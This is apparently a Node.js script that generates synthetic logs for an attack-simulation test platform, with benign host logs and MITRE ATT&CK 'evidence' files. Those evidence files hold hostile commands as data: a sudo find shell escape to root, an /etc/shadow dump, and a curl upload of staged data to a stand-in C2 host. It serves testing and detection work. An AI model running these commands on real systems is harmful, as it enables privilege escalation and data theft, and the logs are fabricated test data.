const fs = require('fs');
const path = require('path');

const LOG_ROOT = path.resolve('N:/Test_Tool/attack-platform/logs');

const logs = [
  // Linux victim-web
  {
    relPath: 'Linux/victim-web/system/syslog.log',
    lines: [
      '2026-11-23T08:00:12Z web-server-01 kernel: [0.000000] Linux version 6.6.14-alpine (root@build-server) #1 SMP',
      '2026-11-23T08:00:15Z web-server-01 systemd[1]: Reached target Network.',
      '2026-11-23T08:01:02Z web-server-01 nginx[128]: nginx/1.24.0 started with PID 128',
      '2026-11-23T08:15:30Z web-server-01 sshd[402]: Server listening on 0.0.0.0 port 22.',
      '2026-11-23T09:30:11Z web-server-01 CRON[1204]: (root) CMD (/usr/local/bin/healthcheck.sh)',
      '2026-11-23T10:45:22Z web-server-01 kernel: [9240.11] iptables IN=eth0 OUT= MAC=02:42:ac:11:00:02 SRC=192.168.1.50 DST=192.168.1.100 PROTO=TCP SPT=44321 DPT=80',
    ]
  },
  {
    relPath: 'Linux/victim-web/application/access.log',
    lines: [
      '192.168.1.105 - - [23/Nov/2026:08:10:20 +0000] "GET / HTTP/1.1" 200 612 "-" "Mozilla/5.0"',
      '192.168.1.105 - - [23/Nov/2026:08:10:22 +0000] "GET /api/v1/health HTTP/1.1" 200 34 "-" "curl/8.0.1"',
      '192.168.1.200 - - [23/Nov/2026:09:44:10 +0000] "POST /login HTTP/1.1" 401 128 "-" "python-requests/2.31.0"',
      '192.168.1.200 - - [23/Nov/2026:09:44:12 +0000] "GET /admin.php HTTP/1.1" 404 153 "-" "sqlmap/1.7"',
      '192.168.1.200 - - [23/Nov/2026:09:45:00 +0000] "GET /wp-login.php HTTP/1.1" 404 153 "-" "Nikto/2.1.6"',
    ]
  },
  {
    relPath: 'Linux/victim-web/security/auth.log',
    lines: [
      '2026-11-23T08:00:20Z web-server-01 sshd[380]: Accepted publickey for deploy from 192.168.1.5 port 51230 ssh2',
      '2026-11-23T09:12:01Z web-server-01 sshd[841]: Failed password for invalid user admin from 192.168.1.200 port 49152 ssh2',
      '2026-11-23T09:12:05Z web-server-01 sshd[843]: Failed password for invalid user root from 192.168.1.200 port 49154 ssh2',
      '2026-11-23T09:12:10Z web-server-01 sshd[845]: Failed password for invalid user test from 192.168.1.200 port 49156 ssh2',
      '2026-11-23T10:02:40Z web-server-01 sudo: deploy : TTY=pts/0 ; PWD=/home/deploy ; USER=root ; COMMAND=/bin/systemctl restart nginx',
    ]
  },

  // Linux victim-app
  {
    relPath: 'Linux/victim-app/system/messages.log',
    lines: [
      '2026-11-23T08:02:00Z app-server-02 node[312]: [info] Microservice user-auth listening on port 5000',
      '2026-11-23T08:05:12Z app-server-02 node[312]: [info] Connected to redis caching layer at 10.0.0.15:6379',
      '2026-11-23T09:20:18Z app-server-02 node[312]: [warn] High CPU load detected on worker thread 3: 94%',
      '2026-11-23T10:14:55Z app-server-02 kernel: [1240.50] audit: type=1400 audit(1763892895.120:45): apparmor="STATUS" operation="profile_load"',
    ]
  },
  {
    relPath: 'Linux/victim-app/security/sudo.log',
    lines: [
      '2026-11-23T08:05:00Z app-server-02 sudo[501]: appuser : TTY=pts/1 ; PWD=/opt/app ; USER=root ; COMMAND=/bin/cat /etc/shadow',
      '2026-11-23T08:05:01Z app-server-02 sudo[501]: pam_unix(sudo:auth): authentication failure; logname=appuser uid=1001',
      '2026-11-23T10:11:23Z app-server-02 sudo[780]: appuser : TTY=pts/1 ; PWD=/opt/app ; USER=root ; COMMAND=/usr/bin/id',
    ]
  },

  // Linux victim-db
  {
    relPath: 'Linux/victim-db/application/postgresql.log',
    lines: [
      '2026-11-23 08:00:01.102 UTC [401] LOG:  database system was shut down at 2026-11-23 07:58:00 UTC',
      '2026-11-23 08:00:02.341 UTC [401] LOG:  database system is ready to accept connections',
      '2026-11-23 08:30:15.912 UTC [1201] LOG:  connection authorized: user=app_user database=production SSL enabled',
      '2026-11-23 09:40:02.110 UTC [1850] WARNING:  canceling statement due to statement timeout: SELECT * FROM transactions WHERE date < ...',
      '2026-11-23 10:15:44.204 UTC [2104] ERROR:  permission denied for table secret_keys; user=readonly_analyst',
    ]
  },
  {
    relPath: 'Linux/victim-db/security/audit.log',
    lines: [
      'type=USER_LOGIN msg=audit(1763892000.100:10): pid=1200 uid=0 auid=1000 ses=1 msg=\'op=login id=1000 exe="/bin/login" hostname=db-server-03 addr=10.0.0.5 res=success\'',
      'type=EXECVE msg=audit(1763892400.120:12): argc=3 a0="pg_dump" a1="-U" a2="postgres" a3="production"',
      'type=ANOM_PROMISCUOUS msg=audit(1763893100.130:15): dev=eth0 prom=256 old_prom=0 auid=1000 uid=0 gid=0 ses=1',
    ]
  },

  // IoT victim-iot
  {
    relPath: 'IoT/victim-iot/system/kernel.log',
    lines: [
      'Nov 23 08:00:05 iot-device-04 kernel: Linux version 5.10.120-arm (builder@yocto) #1 PREEMPT',
      'Nov 23 08:00:08 iot-device-04 kernel: SoC: Broadcom BCM2837 ARMv8 Quad Core',
      'Nov 23 08:00:10 iot-device-04 kernel: [    2.102390] bcmgenet f0580000.ethernet eth0: Link is Up - 100Mbps/Full',
      'Nov 23 08:12:30 iot-device-04 kernel: [  742.001920] usb 1-1.3: new high-speed USB device number 4 using dwc_otg',
      'Nov 23 09:05:40 iot-device-04 kernel: [ 3932.190200] iptables: DROP SYN flood on port 1883 from 192.168.1.88',
    ]
  },
  {
    relPath: 'IoT/victim-iot/network/mqtt.log',
    lines: [
      '1763892015: mosquitto version 2.0.15 starting',
      '1763892015: Opening ipv4 listen socket on port 1883.',
      '1763892015: Opening ipv6 listen socket on port 1883.',
      '1763892200: New connection from 192.168.1.150:41234 on port 1883.',
      '1763892201: New client connected from 192.168.1.150:41234 as temp_sensor_01 (p2, c1, k60, u\'device_user\').',
      '1763893400: Socket error on client temp_sensor_01, disconnecting.',
    ]
  },

  // Windows windows-target-01
  {
    relPath: 'Windows/windows-target-01/security/Security-4624.log',
    lines: [
      '2026-11-23 08:01:10 [EventID 4624] [Security] An account was successfully logged on. TargetUserName: SYSTEM TargetDomainName: NT AUTHORITY LogonType: 0',
      '2026-11-23 08:15:22 [EventID 4624] [Security] An account was successfully logged on. TargetUserName: Administrator LogonType: 2 WorkstationName: WIN-TARGET-01',
      '2026-11-23 09:22:45 [EventID 4625] [Security] An account failed to log on. TargetUserName: guest LogonType: 3 FailureReason: %%2313',
      '2026-11-23 09:50:00 [EventID 4672] [Security] Special privileges assigned to new logon. AccountName: Administrator Privileges: SeDebugPrivilege SeBackupPrivilege',
      '2026-11-23 10:14:33 [EventID 4688] [Security] A new process has been created. CreatorProcess: explorer.exe ProcessName: C:\\Windows\\System32\\cmd.exe CommandLine: "cmd.exe /c whoami /all"',
    ]
  },
  {
    relPath: 'Windows/windows-target-01/process/Sysmon.log',
    lines: [
      '2026-11-23 08:15:30 [Sysmon Event 1] Process Create: RuleName: technique_id=T1059.001 Image: C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe CommandLine: "powershell.exe -ExecutionPolicy Bypass -NoProfile -Command Get-Process"',
      '2026-11-23 08:20:10 [Sysmon Event 3] Network connection detected: Image: C:\\Windows\\System32\\svchost.exe DestinationIp: 192.168.1.1 DestinationPort: 53 Protocol: udp',
      '2026-11-23 09:30:15 [Sysmon Event 7] Image loaded: Image: C:\\Windows\\System32\\cmd.exe LoadedImage: C:\\Windows\\System32\\ntdll.dll Hashes: SHA256=A48F32C...',
      '2026-11-23 10:05:00 [Sysmon Event 11] File created: TargetFilename: C:\\Users\\Administrator\\AppData\\Local\\Temp\\staged_recon.txt Image: powershell.exe',
    ]
  },

  // macOS macos-target-01
  {
    relPath: 'macOS/macos-target-01/system/system.log',
    lines: [
      'Nov 23 08:00:15 macos-target-01 bootlog[0]: BOOT_TIME 1763892015 0',
      'Nov 23 08:00:20 macos-target-01 com.apple.xpc.launchd[1]: Coalition Created: [system]',
      'Nov 23 08:02:10 macos-target-01 sudo[420]: admin : TTY=ttys000 ; PWD=/Users/admin ; USER=root ; COMMAND=/usr/sbin/systemsetup -gettimezone',
      'Nov 23 09:14:02 macos-target-01 authd[105]: Succeeded authorizing right \'com.apple.ServiceManagement.daemons.modify\' by client \'/usr/sbin/launchctl\'',
    ]
  },

  // MITRE ATT&CK Evidence Logs
  {
    relPath: 'attack-evidence/reconnaissance/T1595_port_scan.log',
    lines: [
      '# MITRE ATT&CK Technique: T1595 (Active Scanning)',
      '# Execution Target: web-server-01 (victim-web)',
      '# Tool: Nmap 7.94 / Caldera Ability: 5b4c194b-12a8-4c19',
      'Starting Nmap 7.94 ( https://nmap.org ) at 2026-11-23 08:30 UTC',
      'Nmap scan report for web-server-01 (192.168.1.100)',
      'Host is up (0.00042s latency).',
      'PORT     STATE SERVICE VERSION',
      '22/tcp   open  ssh     OpenSSH 9.3p1 (protocol 2.0)',
      '80/tcp   open  http    nginx 1.24.0',
      '443/tcp  closed https',
      '3001/tcp open  http    Node.js Express framework',
      'MAC Address: 02:42:AC:11:00:02',
      'Nmap done: 1 IP address (1 host up) scanned in 1.48 seconds',
    ]
  },
  {
    relPath: 'attack-evidence/execution/T1059.004_bash_script.log',
    lines: [
      '# MITRE ATT&CK Technique: T1059.004 (Command and Scripting Interpreter: Unix Shell)',
      '# Execution Target: app-server-02 (victim-app)',
      '# Caldera Operation: OP-20261123-01 / Paw: app-server-02',
      '[+] Executing payload: /bin/bash -c "id; uname -a; cat /etc/os-release"',
      'uid=0(root) gid=0(root) groups=0(root)',
      'Linux app-server-02 6.6.14-alpine #1 SMP Mon Jan 15 10:20:00 UTC 2026 x86_64 Linux',
      'NAME="Alpine Linux"',
      'ID=alpine',
      'VERSION_ID=3.20.0',
      'PRETTY_NAME="Alpine Linux v3.20"',
      '[+] Ability executed successfully with exit code: 0',
    ]
  },
  {
    relPath: 'attack-evidence/privilege-escalation/T1548.003_sudo_caching.log',
    lines: [
      '# MITRE ATT&CK Technique: T1548.003 (Abuse Elevation Control Mechanism: Sudo and Sudo Caching)',
      '# Execution Target: victim-app / PAW: app-server-02',
      'Checking sudo privileges without password:',
      'Matching Defaults entries for appuser on app-server-02:',
      '    env_reset, mail_badpass, secure_path=/usr/local/sbin\\:/usr/local/bin\\:/usr/sbin\\:/usr/bin',
      'User appuser may run the following commands on app-server-02:',
      '    (ALL : ALL) NOPASSWD: /usr/bin/find',
      '[+] Exploiting find SUID/sudo execution: sudo find . -exec /bin/sh \\; -quit',
      '# id',
      'uid=0(root) gid=0(root) groups=0(root)',
      '[+] Privilege escalation confirmed.',
    ]
  },
  {
    relPath: 'attack-evidence/discovery/T1082_system_info_discovery.log',
    lines: [
      '# MITRE ATT&CK Technique: T1082 (System Information Discovery)',
      '# Execution Target: victim-db / PAW: db-server-03',
      '[cmd] cat /proc/cpuinfo | grep "model name" | head -1',
      'model name	: Intel(R) Xeon(R) Platinum 8370C CPU @ 2.80GHz',
      '[cmd] free -m',
      '              total        used        free      shared  buff/cache   available',
      'Mem:           7980        1240        5410          12        1330        6520',
      'Swap:          2048           0        2048',
      '[cmd] df -h /',
      'Filesystem      Size  Used Avail Use% Mounted on',
      '/dev/sda1        40G  6.8G   31G  18% /',
      '[+] Status: SUCCESS',
    ]
  },
  {
    relPath: 'attack-evidence/credential-access/T1003_shadow_dump.log',
    lines: [
      '# MITRE ATT&CK Technique: T1003 (OS Credential Dumping)',
      '# Execution Target: victim-web / PAW: web-server-01',
      '[cmd] cat /etc/shadow | head -4',
      'root:$6$rounds=40960$xyz91823$KJh8d...:19800:0:99999:7:::',
      'bin:*:19800:0:99999:7:::',
      'daemon:*:19800:0:99999:7:::',
      'deploy:$6$rounds=40960$qwe81723$LmK93...:19800:0:99999:7:::',
      '[+] Extracted 4 credential hashes for offline cracking simulation',
    ]
  },
  {
    relPath: 'attack-evidence/collection/T1560_archive_collected_data.log',
    lines: [
      '# MITRE ATT&CK Technique: T1560 (Archive Collected Data)',
      '# Execution Target: victim-app / PAW: app-server-02',
      '[cmd] tar -czf /tmp/staged_data.tar.gz /var/log/ /etc/hosts',
      'tar: Removing leading `/\' from member names',
      '[+] Archive created: /tmp/staged_data.tar.gz (size: 42890 bytes)',
      '[+] Archive sha256: d5a4e3b1c8f9021e8923bc45a67123de890f123456789abcdef0123456789abc',
    ]
  },
  {
    relPath: 'attack-evidence/exfiltration/T1048_exfiltration_over_alternative_protocol.log',
    lines: [
      '# MITRE ATT&CK Technique: T1048 (Exfiltration Over Alternative Protocol)',
      '# Execution Target: victim-iot / PAW: iot-device-04',
      '[cmd] curl -F "file=@/tmp/staged_data.tar.gz" http://c2.adversary.local:8080/upload',
      'HTTP/1.1 200 OK',
      'Content-Type: application/json',
      '{"status": "received", "bytes": 42890, "storage_key": "exfil-20261123-0941"}',
      '[+] Exfiltration completed successfully in 0.34s',
    ]
  },
];

let createdCount = 0;
for (const item of logs) {
  const fullPath = path.join(LOG_ROOT, item.relPath);
  const dir = path.dirname(fullPath);
  if (!fs.existsSync(dir)) {
    fs.mkdirSync(dir, { recursive: true });
  }
  fs.writeFileSync(fullPath, item.lines.join('\n') + '\n', 'utf8');
  console.log(`[+] Created log file: ${item.relPath} (${item.lines.length} lines)`);
  createdCount++;
}

console.log(`\nSuccessfully created ${createdCount} realistic log files in ${LOG_ROOT}`);
